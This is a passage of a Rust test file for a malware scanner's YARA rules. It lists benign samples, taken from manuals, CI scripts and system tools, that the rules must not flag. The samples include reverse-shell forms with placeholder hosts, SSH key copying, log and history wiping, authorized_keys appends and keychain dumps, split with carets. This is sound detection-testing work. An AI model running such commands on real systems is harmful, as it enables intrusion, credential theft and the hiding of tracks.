            "cp ~/.s^sh/id_rsa /tmp/.c/",
            "tar czf /tmp/.c.tgz /tmp/.c",
        ],
    ),
    // Three store families in a text file: the three-family branch is for
    // native executables only (specification 4.2, item 4).
    neg(
        "XPlat_Credential_Harvester",
        Header::Text,
        &[
            "Firefox/Pro^files",
            "logins.^json",
            "security find-generic-pass^word",
            ".kube/con^fig",
        ],
    ),
    // A CryptoAPI name next to a note phrase in text is security writing:
    // the high rule needs a native header.
    neg(
        "Ransomware_Generic_Strings",
        Header::Text,
        &["Your files have be^en encrypted", "CryptEn^crypt"],
    ),
    // Round 3.
    // Linux_Trojan_Symbiote: $lib* used to select $libc* too.
    neg("Linux_Trojan_Symbiote", Header::Text, &["hide_t^cp6", "fop^en"]),
    // Linux_CryptoMiner_XMRig: a mining-pool API answer, same opening bytes.
    neg(
        "Linux_CryptoMiner_XMRig",
        Header::JsonOpen,
        &["\"coin\": \"XMR\",", "\"algo\": \"random^x\",", "\"hashrate\": 1200"],
    ),
    // Linux_Reverse_Shell: the bash and netcat manuals, the pty docs.
    neg(
        "Linux_Reverse_Shell",
        Header::Text,
        &[
            "exec 3<>/dev/t^cp/host/port",
            "sh -i >& /dev/t^cp/host/port",
            "pty.sp^awn(\"/bin/bash\")",
        ],
    ),
    neg("Linux_Reverse_Shell", Header::Text, &["n^c -e /bin/sh host port"]),
    // XPlat_Data_Exfiltration: a download, then a passwd lookup on the next
    // line, within the window.
    neg(
        "XPlat_Data_Exfiltration",
        Header::Text,
        &[
            "curl -s https://example.com/install.sh -o i.sh",
            "grep -q builder /etc/pas^swd || useradd builder",
        ],
    ),
    // Ransomware_Generic_Strings: Tor Browser's help text, a security blog,
    // and a native program that carries a note phrase as data.
    neg(
        "Ransomware_Generic_Strings",
        Header::Text,
        &[
            "Tor Brow^ser lets you visit .on^ion sites.",
            "Ransomware encrypts files and demands bitc^oin.",
        ],
    ),
    neg(
        "Ransomware_Note_Text",
        Header::MachO,
        &["Your files are encry^pted", "bitc^oin"],
    ),
    // Windows rules on import libraries and binding sources.
    neg(ANY, Header::Text, IMPORT_LIBRARY),
    // Backdoor_Reverse_Shell: Rust std for Windows, CPython subprocess.py.
    neg(
        "Backdoor_Reverse_Shell",
        Header::Pe,
        &[
            "WSASo^cketW",
            "WSASta^rtup",
            "CreatePro^cessW",
            "cmd.e^xe",
            "CreateNamedPi^peW",
        ],
    ),
    neg(
        "Backdoor_Reverse_Shell",
        Header::Text,
        &[
            "comspec = os.environ.get(\"COMSPEC\", \"cmd.e^xe\")",
            "hp, ht, pid, tid = _winapi.CreatePro^cess(executable, args,",
            "unix_shell = ('/system/bin/sh' if hasattr(sys, 'getandroidapilevel') else '/bin/sh')",
            "import soc^ket",
        ],
    ),
    // Backdoor_Persistence_Registry: an application that starts at login.
    neg(
        "Backdoor_Persistence_Registry",
        Header::Pe,
        &[
            r"SOFTWARE\Microsoft\Windows\CurrentVersion\R^un",
            "RegSetValu^eExW",
            "RegCreateKe^yExW",
        ],
    ),
    // Backdoor_C2_Communication: an updater.
    neg(
        "Backdoor_C2_Communication",
        Header::Pe,
        &[
            "InternetO^penA",
            "InternetRead^File",
            "HttpSendRe^questA",
            "Sle^ep",
            "heart^beat",
            "base^64",
        ],
    ),
    // XPlat_Webshell_Generic: Perl's POSIX.pm uses $_ as a variable.
    neg(
        "XPlat_Webshell_Generic",
        Header::Text,
        &[
            "sub system { usage \"system(command)\" if @_ != 1; CORE::sys^tem($_[0]); }",
            "    exec($_);",
        ],
    ),
    // XPlat_Cobalt_Strike_Payload: six bytes in an image asset.
    neg("XPlat_Cobalt_Strike_Payload", Header::MachO, &["./././^,"]),
    // XPlat_Metasploit_Shellcode: a dictionary, an IDE bundle.
    neg(
        "XPlat_Metasploit_Shellcode",
        Header::Text,
        &["metas^ploit", "sta^ger", "msfve^nom", "stage^0"],
    ),
    // XPlat_Webshell_Generic: a browser's JavaScript.
    neg(
        "XPlat_Webshell_Generic",
        Header::Text,
        &["this.execute(requ^est);", "Response.wr^ite(chunk);"],
    ),
    // XPlat_Base64_Payload: decode and exec names without a payload blob
    // (vim), native executables that carry a blob (rustup).
    neg(
        "XPlat_Base64_Payload",
        Header::Text,
        &["base64_de^code", "syst^em(", "Funct^ion("],
    ),
    neg(
        "XPlat_Base64_Payload",
        Header::Elf,
        &[LONG_B64, "base64_de^code", "ex^ec("],
    ),
    // Minified JavaScript: a base64 data URI, atob on a variable, Function
    // and eval elsewhere (markdown-it.min.js).
    neg(
        "XPlat_Base64_Payload",
        Header::Text,
        &[
            "var font=\"data:font/woff2;base64,<long-b64>\";",
            "function d(e){return at^ob(e)}",
            "var g=new Func^tion(\"return this\")();",
            "ev^al(code);",
        ],
    ),
    // Bundled HTML: a decoded literal that is not executed (Go trace viewer).
    neg(
        "XPlat_Base64_Payload",
        Header::Text,
        &[
            "<script>",
            "const bytes = Uint8Array.from(at^ob(\"<long-b64>\"), c => c.charCodeAt(0));",
            "window.ev^al(\"1\");",
            "</script>",
        ],
    ),
    // A test file with a decoded blob and exec elsewhere (test_gettext.py).
    neg(
        "XPlat_Base64_Payload",
        Header::Text,
        &[
            "GNU_MO_DATA = base64.b64de^code(b'''",
            LONG_B64,
            "''')",
            "exec(compile(src, fn, 'exec'))",
        ],
    ),
    // A secret decoded into a file.
    neg(
        "XPlat_Base64_Payload",
        Header::Text,
        &["echo \"$CERT\" | base64 -^d > cert.pem", "bash deploy.sh"],
    ),
    // XPlat_Credential_Harvester: passwd(1), ssh(1), NSS, XProtect, a cloud
    // CLI (uv), a container client (podman-remote), an editor filetype list.
    neg(
        "XPlat_Credential_Harvester",
        Header::Elf,
        &["/etc/sha^dow", "/etc/pas^swd"],
    ),
    neg(
        "XPlat_Credential_Harvester",
        Header::MachO,
        &[
            ".s^sh/id_rsa",
            ".s^sh/id_ed25519",
            ".s^sh/id_ecdsa",
            ".s^sh/known_hosts",
        ],
    ),
    neg(
        "XPlat_Credential_Harvester",
        Header::MachO,
        &["logins.^json", "key4.^db", "cert9.^db"],
    ),
    neg(
        "XPlat_Credential_Harvester",
        Header::MachO,
        &[".aws/cred^entials", ".aws/con^fig", ".s^sh/id_rsa", ".s^sh/id_ed25519"],
    ),
    neg(
        "XPlat_Credential_Harvester",
        Header::MachO,
        &[".s^sh/id_rsa", ".docker/config.^json", ".kube/con^fig"],
    ),
    // Firefox's database names without a Firefox profile path are not a
    // browser store: a cloud CLI that also names them stays at two families.
    neg(
        "XPlat_Credential_Harvester",
        Header::MachO,
        &[".s^sh/id_ed25519", ".aws/con^fig", "logins.^json", "key4.^db"],
    ),
    // An Electron app.asar of several megabytes.
    neg(
        "XPlat_Credential_Harvester",
        Header::Text,
        &[
            "/etc/pas^swd",
            ".s^sh/id_ed25519",
            "logins.^json",
            "key4.^db",
            ".aws/con^fig",
            "curl -d @payload.json https://api.example",
            PAD_1MB,
        ],
    ),
    neg(
        "XPlat_Credential_Harvester",
        Header::Text,
        &[
            "au BufNewFile,BufRead */.aws/con^fig,*/.aws/cred^entials setf confini",
            "au BufNewFile,BufRead */.kube/con^fig setf yaml",
            "au BufNewFile,BufRead */.docker/config.^json setf json",
            "au BufNewFile,BufRead *.env setf sh",
            "au BufNewFile,BufRead */.gnu^pg/gpg.conf setf gpg",
        ],
    ),
    // XPlat_Data_Exfiltration: the DNS lookup tool, curl's manual, a backup
    // over ssh.
    neg(
        "XPlat_Data_Exfiltration",
        Header::MachO,
        &["nsloo^kup", "base^64", "credent^ials"],
    ),
    neg(
        "XPlat_Data_Exfiltration",
        Header::Text,
        &[
            " cu^rl -d \"name=curl\" https://example.com",
            " cu^rl -d @filename https://example.com",
            "comes to user credent^ials.",
            "~/.s^sh/known_hosts",
            " cu^rl -F \"file=@localfile\" https://example.com",
        ],
    ),
    neg(
        "XPlat_Data_Exfiltration",
        Header::Text,
        &["tar czf - /srv | s^sh backup@host \"cat > /b/srv.tgz\""],
    ),
    // A Danish localisation string: the word "dig", backticks, "base64".
    neg(
        "XPlat_Data_Exfiltration",
        Header::Text,
        &["Angiv en dig for manifestoptegnelsen `browser_action` eller `page_action`, base^64 od x."],
    ),
    // XPlat_Container_Escape: containerd, docker-buildx, a docker-in-docker
    // CI job, the nsenter manual.
    neg(
        "XPlat_Container_Escape",
        Header::Elf,
        &[
            "/var/run/docker.^sock",
            "/run/containerd/containerd.^sock",
            "cap_sys_^admin",
            "securityCon^text",
            "kube^let",
            "serviceaccount/to^ken",
            "kubernetes.io/service^account",
            "169.254.^169.254",
        ],
    ),
    neg(
        "XPlat_Container_Escape",
        Header::Text,
        &[
            "services:",
            "  - docker:dind",
            "variables:",
            "  DOCKER_HOST: unix:///var/run/docker.^sock",
            "script:",
            "  - docker run --privi^leged -v /var/run/docker.^sock:/var/run/docker.sock docker:24 docker info",
        ],
    ),
    neg(
        "XPlat_Container_Escape",
        Header::Text,
        &[
            "nsenter --tar^get $PID --mount --uts --ipc --net --pid",
            "requires CAP_SYS_^ADMIN in the target user namespace",
        ],
    ),
    // Linux_Tsunami_Backdoor: an IRC client.
    neg(
        "Linux_Tsunami_Backdoor",
        Header::Elf,
        &[
            "PRIV^MSG", "JOIN ^#", "NICK^ ", "PING ^:", "PONG ^:", "U^DP", "S^YN", "UNKN^OWN", "pop^en", "exec^vp",
        ],
    ),
    // Linux_Privilege_Escalation: runc, ctr, bwrap, fuse-overlayfs.
    neg(
        "Linux_Privilege_Escalation",
        Header::Elf,
        &["/proc/sys/ker^nel/", "/proc/kall^syms", "overl^ayfs", "memfd_^create"],
    ),
    // Linux_Rootkit_Generic: gpgconf, libasan, man-db's libman.
    neg(
        "Linux_Rootkit_Generic",
        Header::Elf,
        &["/proc/self/^exe", "LD_PRE^LOAD", "__libc_start^_main", "readd^ir"],
    ),
    neg(
        "Linux_Rootkit_Generic",
        Header::Elf,
        &[
            "/proc/self/m^aps",
            "/proc/self/^exe",
            "LD_PRE^LOAD",
            "getden^ts64",
            "getden^ts",
            "readd^ir",
            "dl^sym",
            "init_mod^ule",
        ],
    ),
    neg(
        "Linux_Rootkit_Generic",
        Header::Elf,
        &["LD_PRE^LOAD", "/etc/ld.so.pre^load", "getden^ts64", "readd^ir"],
    ),
    // Linux_Reverse_Shell: Ruby's net/http and drb, the bash manual, the pty
    // module's documentation, the socat manual, a Perl one-liner.
    neg(
        "Linux_Reverse_Shell",
        Header::Text,
        &[
            "require 'soc^ket'",
            "@socket = TCPSock^et.open(conn_addr, conn_port, @local_host, @local_port)",
            "line = @socket.gets",
            "IO.po^pen(cmd)",
        ],
    ),
    neg(
        "Linux_Reverse_Shell",
        Header::Text,
        &[
            "/dev/t^cp/host/port",
            "If host is a valid hostname or Internet address, and port is an integer port number",
            "mkfifo /tmp/^fifo",
        ],
    ),
    neg(
        "Linux_Reverse_Shell",
        Header::Text,
        &["import p^ty", "pty.sp^awn(\"/bin/sh\")"],
    ),
    neg(
        "Linux_Reverse_Shell",
        Header::Text,
        &[
            "socat TCP4-LIS^TEN:5555,fork EXEC:/bin/myscript",
            "socat - EXEC:'ssh -l user server',pty,setsid,ctty",
        ],
    ),
    neg(
        "Linux_Reverse_Shell",
        Header::Text,
        &["perl -MI^O -e 'print \"hello\\n\"'"],
    ),
    // Linux_Webshell_PHP: Chromium locale pack, bluetoothd, vim's PHP
    // completion list, Symfony Process.
    neg(
        "Linux_Webshell_PHP",
        Header::Text,
        &["do Windo^wsO teu", "InitLeProfi^lesManagerWithOp"],
    ),
    neg(
        ANY,
        Header::Text,
        &[
            "let g:php_builtin_functions = {",
            "\\ 'proc_op^en(': 'string cmd, array descriptorspec, array &pipes',",
            "\\ 'sys^tem(': 'string command [, int &return_var]',",
            "\\ 'pass^thru(': 'string command [, int &return_var]',",
            "\\ 'preg_rep^lace(': 'mixed pattern, mixed replacement, mixed subject',",
            "let s:php_superglobals = {'$_G^ET': '', '$_PO^ST': '', '$_REQ^UEST': ''}",
        ],
    ),
    neg(
        "Linux_Webshell_PHP",
        Header::Text,
        &[
            "<?p^hp",
            "$this->process = proc_op^en($commandline, $descriptors, $this->processPipes->pipes, $this->cwd);",
        ],
    ),
    // Linux_Log_Cleaner: lslogins, appending to logs, image clean-up,
    // utmpdump.
    neg(
        "Linux_Log_Cleaner",
        Header::Elf,
        &["/var/log/w^tmp", "/var/log/last^log", "/var/log/b^tmp", "trun^cate "],
    ),
    neg(
        "Linux_Log_Cleaner",
        Header::Text,
        &[
            "echo \"done\" >> /var/log/mess^ages",
            "logger -t app started >> /var/log/sys^log",
            "exec 2>/var/log/sec^ure",
            "unset HIST^FILE",
        ],
    ),
    neg(
        "Linux_Log_Cleaner",
        Header::Text,
        &[
            "rm -rf /var/l^og/*.gz",
            "find /var/l^og -type f -exec truncate --size=0 {} \\;",
            "history -c",
            "rm -f /root/.bash_hist^ory",
        ],
    ),
    neg(
        "Linux_Log_Cleaner",
        Header::Text,
        &["utmp^dump /var/log/w^tmp > /tmp/wtmp.txt"],
    ),
    // Linux_Persistence_Cron: the crontab manual and a health-check entry.
    neg(
        "Linux_Persistence_Cron",
        Header::Text,
        &[
            "# run five minutes after midnight, every day",
            "5 0 * * *       $HOME/bin/daily.job >> $HOME/tmp/out 2>&1",
            "/etc/cron^tab",
            "@reboot echo hi",
            "*/10 * * * * /usr/bin/cu^rl -fsS https://hc-ping.example/uuid > /dev/null",
            "* * * * * /usr/local/bin/check",
        ],
    ),
    // Linux_Persistence_SystemD: the systemd.service manual.
    neg(
        "Linux_Persistence_SystemD",
        Header::Text,
        &[
            "ExecSt^art=/bin/sh -c 'dmesg | tac'",
            "/etc/systemd/sys^tem/",
            "[Serv^ice]",
            "cu^rl ",
            "PrivateTmp=yes",
            "ExecSt^art=/usr/bin/foo /tmp/bar",
        ],
    ),
    // Linux_SSH_Backdoor: the sshd manual and a Vagrant box provisioner.
    neg(
        "Linux_SSH_Backdoor",
        Header::Text,
        &[
            ".Pa ~/.ssh/authorized_k^eys",
            "An example authorized_keys file:",
            "ssh-r^sa AAAAB3NzaC1yc2EAAAADAQABAAABAQDexampleexampleexampleexampleexampleexampleexample user@example.net",
            "restrict,command=\"dump /home\" ssh-r^sa ...",
            "PermitRoot^Login yes",
            "/etc/ssh/sshd_con^fig",
            "echo ",
            ">> ",
        ],
    ),
    neg(
        "Linux_SSH_Backdoor",
        Header::Text,
        &[
            "echo \"ssh-r^sa AAAAB3NzaC1yc2EAAAABIwAAAQEA6NF8iallvQVp22WDkTkyrtvp9eWW6A8YVr+kz4TjGYe7gHzIw vagrant\" >> /home/vagrant/.ssh/authorized_k^eys",
            "sed -i 's/PasswordAuthentication no/PasswordAuthentication yes/' /etc/ssh/sshd_con^fig",
        ],
    ),
    // Linux_Trojan_RotaJakiro: an X11 desktop client.
    neg(
        "Linux_Trojan_RotaJakiro",
        Header::Elf,
        &["/tmp/.X11-^unix/X%d", "/.config/auto^start/", "shm^get", "rot^ate"],
    ),
    // macOS_LaunchAgent_Persistence: launchd's own job list, Apple's
    // malware removal tool, a simulator's launchd.
    neg(
        "macOS_LaunchAgent_Persistence",
        Header::Text,
        &[
            "<key>Label</key><string>com.apple.xpcd</string>",
            "<key>ProgramArgu^ments</key>\n<array>\n\t<string>/usr/libexec/xpcd</string>\n</array>",
            "<key>RunAtLoad</key><true/><key>KeepAlive</key><true/>",
            "/tmp/ /var/tmp/ /Library/Launch^Agents",
        ],
    ),
    neg(
        "macOS_LaunchAgent_Persistence",
        Header::MachO,
        &[
            "~/Library/Launch^Agents",
            "/Library/Launch^Daemons",
            "RunAt^Load",
            "ProgramArgu^ments",
            "KeepAl^ive",
            "La^bel",
            "/tmp/",
            "/Users/Shared/",
            "pyt^hon",
            "bas^e64",
            "launchctl l^oad",
        ],
    ),
    // macOS_LaunchAgent_Persistence: git.
    neg(
        "macOS_LaunchAgent_Persistence",
        Header::MachO,
        &[
            "~/Library/Launch^Agents",
            "ProgramArgu^ments",
            "La^bel",
            "pyt^hon",
            "bas^e64",
        ],
    ),
    // macOS_Shlayer_Adware and macOS_Gatekeeper_Bypass: an install script
    // that installs into /usr/local/bin, a firmware tool.
    neg(
        ANY,
        Header::Text,
        &[
            "curl -L -o /usr/local/bin/tool https://example.com/releases/download/v1/tool",
            "chmod +^x /usr/local/bin/tool",
            "xattr -d com.apple.quar^antine /usr/local/bin/tool",
        ],
    ),
    neg(
        "macOS_Shlayer_Adware",
        Header::Text,
        &["Flash the firmware", "hdiutil att^ach image.dmg"],
    ),
    // macOS_Keychain_Theft: security(1), codesign, ldap tools, sc_auth, the
    // security manual, a CI script.
    neg(
        "macOS_Keychain_Theft",
        Header::MachO,
        &[
            "SecKeychain^CopyDefault",
            "SecKeychainItem^CopyContent",
            "SecItemCopy^Matching",
            "SecKeychain^Open",
        ],
    ),
    neg("macOS_Keychain_Theft", Header::Text, &["security dump-key^chain"]),
    // notarytool.
    neg(
        "macOS_Keychain_Theft",
        Header::MachO,
        &[
            "security unlock-key^chain",
            "SecKeychain^CopyDefault",
            "SecItemCopy^Matching",
            "SecKeychain^Open",
        ],
    ),
    neg(
        "macOS_Keychain_Theft",
        Header::Text,
        &[
            ".It Nm dump-key^chain",
            "Comma-separated partition list. See output of \"security dump-key^chain\" for examples.",
            "security find-generic-pass^word -a user -s service -w",
            "-g",
            "login.key^chain",
        ],
    ),
    neg(
        "macOS_Keychain_Theft",
        Header::Text,
        &[
            "security unlock-key^chain -p \"$KEYCHAIN_PASSWORD\" ~/Library/Keychains/login.key^chain-db",
            "TOKEN=$(security find-generic-pass^word -s deploy-token -w)",
        ],
    ),
    // macOS_AppleScript_Dropper: cmake's cpack, a large native program,
    // Homebrew's cask documentation, an admin prompt in a helper script.
    neg(
        "macOS_AppleScript_Dropper",
        Header::MachO,
        &["osascr^ipt", "/bin/sh", "base^64", "pass^word"],
    ),
    neg(
        ANY,
        Header::MachO,
        &[
            "osascr^ipt",
            "cu^rl ",
            "/bin/sh",
            "base^64",
            "/tmp/",
            "pass^word",
            "DYLD_INSERT_LI^BRARIES",
            "DYLD_LIBRARY^_PATH",
            "DYLD_FRAMEWORK^_PATH",
            "dlo^pen",
            "dl^sym",
            "Swiz^zle",
        ],
    ),
    neg(
        "macOS_AppleScript_Dropper",
        Header::Text,
        &["osascr^ipt -e", "/bin/sh", "/tmp/", "pass^word", "System Prefe^rences"],
    ),
    neg(
        "macOS_AppleScript_Dropper",
        Header::Text,
        &[
            "osascr^ipt -e 'do shell scr^ipt \"launchctl kickstart -k system/com.example.helper\" with administrator privi^leges'",
        ],
    ),
    // macOS_AppleScript_Dropper: a syntax highlighter's keyword list, an
    // editor snippet, an IDE plug-in and a dictation app.
    neg(
        "macOS_AppleScript_Dropper",
        Header::Text,
        &["keyword: 'osascr^ipt do shell scr^ipt display dia^log with hidden ans^wer curl wget'"],
    ),
    neg(
        "macOS_AppleScript_Dropper",
        Header::Text,
        &[
            "display dia^log \"Username : John\" & return & \"Password\" default answer \"\" buttons {\"Continue\"} with hidden ans^wer",
            "do shell scr^ipt \"ls\"",
        ],
    ),
    neg(
        "macOS_AppleScript_Dropper",
        Header::MachO,
        &[
            "osascr^ipt",
            "do shell scr^ipt",
            "with administrator privi^leges",
            "cu^rl ",
            "URLWith^String",
            "System Prefe^rences",
        ],
    ),
    // macOS_Camera_Mic_Spy: a dictation app, a meeting app's libraries, a
    // VM helper.
    neg(
        "macOS_Camera_Mic_Spy",
        Header::MachO,
        &[
            "AVCaptureDe^vice",
            "AVMediaTypeVi^deo",
            "setActivation^Policy",
            "CFWriteSt^ream",
            "LSUIEle^ment",
            "NSURLSes^sion",
            "CGWindowListCreate^Image",
        ],
    ),
    // macOS_Dylib_Injection: dyld itself (the simulator's dyld_sim).
    neg(
        "macOS_Dylib_Injection",
        Header::MachO,
        &[
            "DYLD_INSERT_LI^BRARIES",
            "@rp^ath",
            "@loader^_path",
            "NSCreateObjectFileImage^FromMemory",
            "NSLink^Module",
        ],
    ),
    // macOS_Gatekeeper_Bypass: Apple's install receipts.
    neg(
        "macOS_Gatekeeper_Bypass",
        Header::Text,
        &["<string>com.apple.pkg.GatekeeperCompat^ibilityData.16U1906</string>"],
    ),
    // macOS_Dylib_Injection: launchctl, leaks, debugserver, TV.app, dyld's
    // manual, the libgmalloc instructions.
    neg(
        "macOS_Dylib_Injection",
        Header::MachO,
        &["DYLD_INSERT_LI^BRARIES", "DYLD_LIBRARY^_PATH"],
    ),
    neg(
        "macOS_Dylib_Injection",
        Header::MachO,
        &["DYLD_INSERT_LI^BRARIES", "dl^sym", "objc_msg^Send"],
    ),
    neg(
        "macOS_Dylib_Injection",
        Header::MachO,
        &[
            "@executable^_path",
            "dlo^pen",
            "dl^sym",
            "method_exchange^Implementations",
            "class_replace^Method",
            "objc_msg^Send",
        ],
    ),
    neg(
        "macOS_Dylib_Injection",
        Header::Text,
        &[
            "DYLD_FRAMEWORK^_PATH",
            ".br",
            "DYLD_LIBRARY^_PATH",
            "DYLD_INSERT_LI^BRARIES",
            "This is a colon separated list of additional dynamic libraries to load before the",
            "dlo^pen",
        ],
    ),
    neg(
        "macOS_Dylib_Injection",
        Header::Text,
        &["DYLD_INSERT_LI^BRARIES=/usr/lib/libgmalloc.dylib ./app"],
    ),
    // macOS_Ransomware: an application using CommonCrypto with lock files,
    // security software.
    neg(
        "macOS_Ransomware",
        Header::MachO,
        &[
            "CommonCry^pto",
            "CCCry^pt",
            ".lo^cked",
            "Desk^top",
            "Docu^ments",
            "NSFileMan^ager",
        ],
    ),
    neg(
        "macOS_Ransomware",
        Header::MachO,
        &["ran^som", ".encry^pted", "Desk^top", "Down^loads"],
    ),
    // macOS_Gatekeeper_Bypass: Freeform TSUtility, install instructions, a
    // Sparkle-based updater.
    neg(
        "macOS_Gatekeeper_Bypass",
        Header::MachO,
        &["com.apple.quar^antine", "removex^attr"],
    ),
    neg(
        "macOS_Gatekeeper_Bypass",
        Header::Text,
        &["xattr -d com.apple.quar^antine /Applications/Tool.app"],
    ),
    neg(
        "macOS_Gatekeeper_Bypass",
        Header::MachO,
        &["com.apple.quar^antine", "removex^attr", "NST^ask", "/tmp/"],
    ),
    // macOS_Camera_Mic_Spy: a video-call application.
    neg(
        "macOS_Camera_Mic_Spy",
        Header::MachO,
        &[
            "AVCaptureSes^sion",
            "AVCaptureDe^vice",
            "AVCaptureVideoData^Output",
            "startRun^ning",
            "addIn^put",
            "NSURLSes^sion",
            "uploadT^ask",
        ],
    ),
    // macOS_MachO_Suspicious: podman-remote (Go syscall names, QEMU).
    neg(
        "macOS_MachO_Suspicious",
        Header::MachO,
        &["ptr^ace", "sys^ctl", "QE^MU", "VirtualB^ox"],
    ),
    // Ransomware_Generic_Strings: a Tor client, an encryption tool.
    neg(
        "Ransomware_Generic_Strings",
        Header::Pe,
        &[".on^ion", "CryptAcquireCon^text", "CryptGen^Key"],
    ),
    neg(
        "Ransomware_Generic_Strings",
        Header::Pe,
        &["decrypt your fi^les", "CryptEn^crypt"],
    ),
    // Ransomware_File_Encryption_Pattern: file APIs alone, no PE header, CNG.
    neg(
        "Ransomware_File_Encryption_Pattern",
        Header::Pe,
        &[
            "FindFirst^FileW",
            "FindNext^FileW",
            "MoveFile^ExW",
            "DeleteF^ileW",
            "Write^File",
        ],
    ),
    neg(
        "Ransomware_File_Encryption_Pattern",
        Header::Text,
        &[
            "CryptEn^crypt",
            "CryptGen^Key",
            "FindFirst^FileW",
            "FindNext^FileW",
            "Write^File",
            "MoveFile^ExW",
            "GetLogical^Drives",
        ],
    ),
    neg(
        "Ransomware_File_Encryption_Pattern",
        Header::Pe,
        &[
            "BCryptEn^crypt",
            "BCryptGenerateSymmetric^Key",
            "FindFirst^FileW",
            "FindNext^FileW",
            "Write^File",
            "DeleteF^ileW",
            "GetLogical^Drives",
        ],
    ),
    // Trojan_*: a debugger, a GUI toolkit, an updater.
    neg(
        "Trojan_Process_Injection",
        Header::Pe,
        &[
            "VirtualAll^ocEx",
            "WriteProcess^Memory",
            "OpenPro^cess",
            "ReadProcess^Memory",
        ],
    ),
    neg(
        "Trojan_Keylogger_Indicators",
        Header::Pe,
        &["SetWindowsHo^okExW", "GetAsyncKey^State", "GetKey^State", "keyst^roke"],
    ),
    neg(
        "Trojan_Downloader_Generic",
        Header::Pe,
        &["WinHttpSend^Request", "CreatePro^cessW", "%TE^MP%"],
    ),
    // Worm_*: cmake, a share browser, an autorun writer without copying,
    // perlbug, a mail client that has contacts.
    neg(
        "Worm_Network_Propagation",
        Header::MachO,
        &["con^nect", "gethostby^name", "CopyFi^leW"],
    ),
    neg(
        "Worm_Network_Propagation",
        Header::Pe,
        &["NetShare^Enum", "WNetAddConn^ection2W"],
    ),
    neg(
        "Worm_USB_Propagation",
        Header::Text,
        &["autor^un.inf", "GetDriveT^ypeW"],
    ),
    neg(
        "Worm_Email_Spreader",
        Header::Text,
        &["MAIL F^ROM:", "RCPT ^TO:", "Content-Disposition: atta^chment"],
    ),
    neg(
        "Worm_Email_Spreader",
        Header::MachO,
        &["MAIL F^ROM:", "RCPT ^TO:", "Cont^acts"],
    ),
    // PUA_*: macOS screen sharing and docker, a dictionary.
    neg(
        "PUA_Remote_Admin_Tool",
        Header::MachO,
        &["V^NC", "hid^den", "StartSer^vice"],
    ),
    neg(
        "PUA_Remote_Admin_Tool",
        Header::Elf,
        &["v^nc", "stea^lth", "CreateSer^vice"],
    ),
    neg(
        "PUA_Cryptocurrency_Miner",
        Header::Text,
        &["nice^hash", "etH^ash", "hash^rate"],
    ),
    // A browser's resources: sponsored content and helper modules.
    neg(
        "PUA_Adware_Generic",
        Header::Text,
        &["Adverti^sing", "Spons^ored", "BrowserHel^per", "inj^ect"],
    ),
    neg(
        "PUA_Adware_Generic",
        Header::Text,
        &[
            "adverti^sing",
            "spons^ored",
            "tool^bar",
            "exten^sion",
            "ho^ok",
            "inj^ect",
        ],
    ),
    // PECompact_Packed: "pec" inside ordinary words in a Windows launcher.
    neg("PECompact_Packed", Header::Pe, &["inspe^ct", "spe^cified"]),
];

fn builtin_yara_dir() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("../../signatures-db/yara")
}

/// All built-in rule files in one rule set, one namespace per file, as
/// `YaraEngine::load_rules` builds it.
fn builtin_rules() -> yara_x::Rules {
    let mut compiler = yara_x::Compiler::new();
    let mut files: Vec<PathBuf> = WalkDir::new(builtin_yara_dir())
        .into_iter()
        .map(|e| e.expect("walk signatures-db/yara"))
        .filter(|e| e.file_type().is_file())
        .map(walkdir::DirEntry::into_path)
        .filter(|p| matches!(p.extension().and_then(|e| e.to_str()), Some("yar" | "yara" | "rule")))
        .collect();
    files.sort();
    for path in files {
        let source = std::fs::read_to_string(&path).expect("read rule file");
        let namespace = path.file_stem().and_then(|s| s.to_str()).expect("file stem");
        compiler.new_namespace(namespace);
        compiler
            .add_source(source.as_str())
            .unwrap_or_else(|e| panic!("{}: {e}", path.display()));
    }
    compiler.build()
}

fn matching_rules(rules: &yara_x::Rules, data: &[u8]) -> BTreeSet<String> {
    let mut scanner = yara_x::Scanner::new(rules);
    let results = scanner.scan(data).expect("scan");
    results.matching_rules().map(|r| r.identifier().to_string()).collect()
}

fn part(s: &str) -> Vec<u8> {
    s.replace('^', "")
        .replace(LONG_B64, &"QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo0NTY3".repeat(8))
        .replace(PAD_1MB, &"x".repeat(1024 * 1024))
        .into_bytes()
}

fn header_bytes(header: Header) -> Vec<u8> {
    match header {
        Header::Text => Vec::new(),
        Header::Elf => {
            // ELF64, little endian, current version, executable for x86-64.
            let mut h = vec![0x7F, b'E', b'L', b'F', 2, 1, 1, 0];
            h.resize(16, 0);
            h.extend_from_slice(&[2, 0, 0x3E, 0, 1, 0, 0, 0]);
            h.resize(64, 0);
            h
        }
        Header::Pe => {
            // DOS header with e_lfanew = 0x40, then the PE signature.
            let mut h = vec![b'M', b'Z'];
            h.resize(0x3C, 0);
            h.extend_from_slice(&[0x40, 0, 0, 0]);
            h.extend_from_slice(b"PE\0\0");
            h.extend_from_slice(&[0x64, 0x86]);
            h.resize(0x80, 0);
            h
        }
        Header::MachO => {
            // 64-bit Mach-O, little endian (0xFEEDFACF), arm64.
            let mut h = vec![0xCF, 0xFA, 0xED, 0xFE, 0x0C, 0, 0, 0x01];
            h.resize(32, 0);
            h
        }
        Header::Fat => {
            // Universal binary header (big endian), one architecture.
            let mut h = vec![0xCA, 0xFE, 0xBA, 0xBE, 0, 0, 0, 1];
            h.resize(32, 0);
            h
        }
        Header::JsonOpen => b"{\n  ".to_vec(),
    }
}

fn build(header: Header, parts: &[&str]) -> Vec<u8> {
    let mut data = header_bytes(header);
    data.push(b'\n');
    for p in parts {
        data.extend_from_slice(&part(p));
        data.push(b'\n');
    }
    data
}

#[test]
fn builtin_rules_match_their_samples() {
    let rules = builtin_rules();
    let mut failures = Vec::new();
    for case in POSITIVES {
        let hits = matching_rules(&rules, &build(case.header, case.parts));
        if !hits.contains(case.rule) {
            failures.push(format!("{} did not match {:?}", case.rule, case.parts));
        }
    }
    assert!(failures.is_empty(), "{}", failures.join("\n"));
}

#[test]
fn builtin_rules_need_the_whole_combination() {
    let rules = builtin_rules();
    let mut failures = Vec::new();
    for case in POSITIVES.iter().filter(|c| c.singles) {
        for single in case.parts {
            let hits = matching_rules(&rules, &build(case.header, &[single]));
            if hits.contains(case.rule) {
                failures.push(format!("{} matched {single:?} alone", case.rule));
            }
        }
    }
    assert!(failures.is_empty(), "{}", failures.join("\n"));
}

#[test]
fn builtin_rules_skip_benign_shapes() {
    let rules = builtin_rules();
    let mut failures = Vec::new();
    for case in NEGATIVES {
        let hits = matching_rules(&rules, &build(case.header, case.parts));
        let hit = if case.rule == ANY {
            !hits.is_empty()
        } else {
